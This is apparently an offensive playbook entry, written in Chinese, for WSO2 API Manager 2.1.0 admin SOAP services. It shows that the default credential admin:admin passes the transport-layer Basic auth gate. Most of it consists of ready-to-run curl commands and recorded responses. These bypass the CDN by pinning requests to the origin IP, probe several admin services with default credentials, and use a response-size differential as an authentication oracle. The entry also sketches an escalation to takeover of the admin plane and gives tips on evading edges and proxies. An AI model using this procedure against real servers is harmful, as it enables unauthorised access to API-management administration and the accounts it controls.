# WSO2 APIM 2.1.0 管理服务：传输层 Basic 对默认口令 admin/admin 放行（认证闸门分叉）

## 一句话
同一端点、同一 SOAP action，只换 HTTP Basic 凭据：
`admin:<任意错误口令>` → 500/448B / Carbon **50977 Authentication failure**；
`admin:admin` → 500/**370B** / 服务级空异常（`...UserAdminException`）。
差分稳定、跨三个管理服务复现 ⇒ **默认口令在传输层认证闸门上被接受**。

> 边界：本节点为缺后端用户存储/注册表的 APIM 网关，越闸后所有操作抛无消息异常，
> `/carbon/` 与 `?wsdl` 恒 403，未取得任何数据/会话/写操作。
> 定性为「默认凭据过闸被确认」，不是「管理面已接管」。

## 前置条件
1. 已定位 WSO2 APIM / Carbon 2.x 源站（本例 `WSO2 API Manager-2.1.0`，另有条目覆盖版本指纹）。
2. 能直连源站 IP，Host/SNI 用真实域名；**边缘 CDN 对 `/services/*` 常统一 403，必须绕边缘**。
3. 零凭据即可（无 Cookie、无 Token）。
4. 请求间隔 ≥5s；限流段不要压测。

```bash
BASE=https://<HOST>
CURL="curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> -m 20"
```

## 1) 负向基线（先拿「未过闸」指纹）

```bash
$CURL -X POST "$BASE/services/UserAdmin" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:listUsers"' \
  -H "Authorization: Basic $(printf 'admin:Bogus123!x' | base64 -w0)" \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><getUserList xmlns="http://org.apache.axis2/xsd"/></soap:Body></soap:Envelope>' \
  -D - -o base.bin
```

实测：

```
HTTP/1.1 500
Content-Type: application/soap+xml; charset=utf-8; action="urn:listUsersUserAdminUserAdminException"
448B
<soapenv:Fault>
  <soapenv:Code><soapenv:Value>axis2ns...:50977</soapenv:Value></soapenv:Code>
  <soapenv:Reason><soapenv:Text>Authentication failure</soapenv:Text></soapenv:Reason>
</soapenv:Fault>
```

同形（均 448B / 50977）：`admin:password`、`admin:admin123`、`admin:Admin@123`、`zzzz:x`、`zzz:admin`。

## 2) 正向分叉（只换凭据，其余一字不改）

```bash
$CURL -X POST "$BASE/services/UserAdmin" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:listUsers"' \
  -H "Authorization: Basic $(printf 'admin:admin' | base64 -w0)" \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><getUserList xmlns="http://org.apache.axis2/xsd"/></soap:Body></soap:Envelope>' \
  -D - -o pos.bin
```

实测：

```
HTTP/1.1 500
Content-Type: application/soap+xml; charset=utf-8; action="urn:listUsersUserAdminUserAdminException"
370B   md5 bca0e15474c54c72d391767f2857178c
<soapenv:Fault>
  <soapenv:Code><soapenv:Value>soapenv:Receiver</soapenv:Value></soapenv:Code>
  <soapenv:Reason><soapenv:Text>unknown</soapenv:Text></soapenv:Reason>
</soapenv:Fault>
```

4 次重复一致 ⇒ 已越过 50977，进入服务实现后抛空异常。

## 3) 跨服务复现（排除单服务特例）

| 服务 | action | admin:admin | admin:Bogus123!x |
|---|---|---|---|
| `UserAdmin` | `urn:listUsers` | 500 / 370B / 空异常 | 500 / 448B / 50977 |
| `RemoteUserStoreManagerService` | `urn:isReadOnly`、`urn:getUserList` | 500 / 370B / 空异常 | 500 / 448B / 50977 |
| `IdentityApplicationManagementService` | `urn:getAllApplicationBasicInfo`、`urn:getAllIdentityProviders` | 500 / 370B / 空异常 | 500 / 448B / 50977 |

```bash
$CURL -X POST "$BASE/services/RemoteUserStoreManagerService" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:isReadOnly"' \
  -H "Authorization: Basic $(printf 'admin:admin' | base64 -w0)" \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><isReadOnly xmlns="http://org.apache.axis2/xsd"/></soap:Body></soap:Envelope>'
# → 500 / 370B / action="urn:isReadOnlyRemoteUserStoreManagerServiceUserStoreException"
```

## 4) 判据三态表（必须在同一端点 / 同一 action 内比较）

| 观察 | 含义 |
|---|---|
| 无 `Authorization` → 401 + `WWW-Authenticate: Basic realm="WSO2 API Manager"`（0B） | 传输层 Basic 门存在 |
| `admin:`（空口令）或 WS-Security UsernameToken → 401 / 0B | 不接受空口令，也不接受 wsse |
| 错误口令 → 500 / **448B** / fault `50977 Authentication failure` | 未过闸（Carbon 业务层拒绝） |
| `admin:admin` → 500 / **370B** / 服务级空异常 | **该组 Basic 凭据已被闸门接受** |

**关键警告**：370B 是「无消息通用异常体」，不同服务、乃至 `AuthenticationAdmin.login` 失败都可能返回同一 md5
（本例 `bca0e15474c54c72d391767f2857178c`）。所以**只能同端点 A/B 差分**，不能把裸 370B 当成功信号，
也不能拿别的服务的 370B 类推。

## 5) 影响边界（照实记录，别误报接管）

```bash
$CURL -D- "$BASE/carbon/"                       # → 403 / 93B "Request forbidden by administrative rules"
$CURL -D- "$BASE/carbon/admin/login_action.jsp" # → 403（admin/admin 与错误口令两态一致）
$CURL -D- "$BASE/services/UserAdmin?wsdl"       # → 403 "Access to service metadata for service: UserAdmin has been forbidden"
```

- 上述 403 是 WSO2 自身配置（`HideAdminServiceWSDLs=true`、web.xml security-constraint），**只挡元数据/控制台，不挡 invoke**。
- 越闸后若所有操作都抛空异常（缺后端用户存储、注册表不可用），说明只是闸门级命中：**没有数据、没有会话**。
- 升级条件（未验证）：同一用户存储在可用的管理节点上共享时，该默认口令即可用于 APIM 管理面接管
  （发布/撤销 API、改用户角色、读订阅密钥）。

## 6) 已知冲突点（务必记住）

`AuthenticationAdmin` 的 SOAP `login(admin, admin)` 返回 370B `AuthenticationException`，与错误口令**同形** ——
即服务级登录并不认该口令，而传输层 Basic 闸门放行同一凭据。两者是不同层，**不要用 login 的失败否定 Basic 的通过**。
另：从 OAuth2 端点匿名签发的 Bearer（含 role=admin 的 JWT）在此一律落 50977，Carbon 管理面与 OAuth 角色体系割裂。

## 7) 常见失败原因
1. 打到 CDN/边缘：全路径 403/404 或 HTML → `--resolve`/`--connect-to` 钉源站，保持真实 SNI/Host。
2. 本机代理/fake-ip：拿到代理的 200 页 → 一律 `--noproxy '*'`（Python `trust_env=False`）。
3. SOAP 1.1 写法：action 必须在 `Content-Type: application/soap+xml; ...; action="urn:xxx"`，用 `SOAPAction` 头常 400/500。
4. 命名空间错：`listUsers` 用 `http://org.apache.axis2/xsd`，写错回 `EPR for the Operation not found`。
5. 目标已正确隔离：`/services/` 404/403 且各法一致 → 本条不成立，收手。

## 8) 关联条目
- `wso2-apim-carbon-axis2-admin-services-origin-exposure-login`
  —— 服务面匿名枚举、`Version` 精确版本、`AuthenticationAdmin` 口令 oracle、Bearer→50977、WSDL/控制台 403 反证。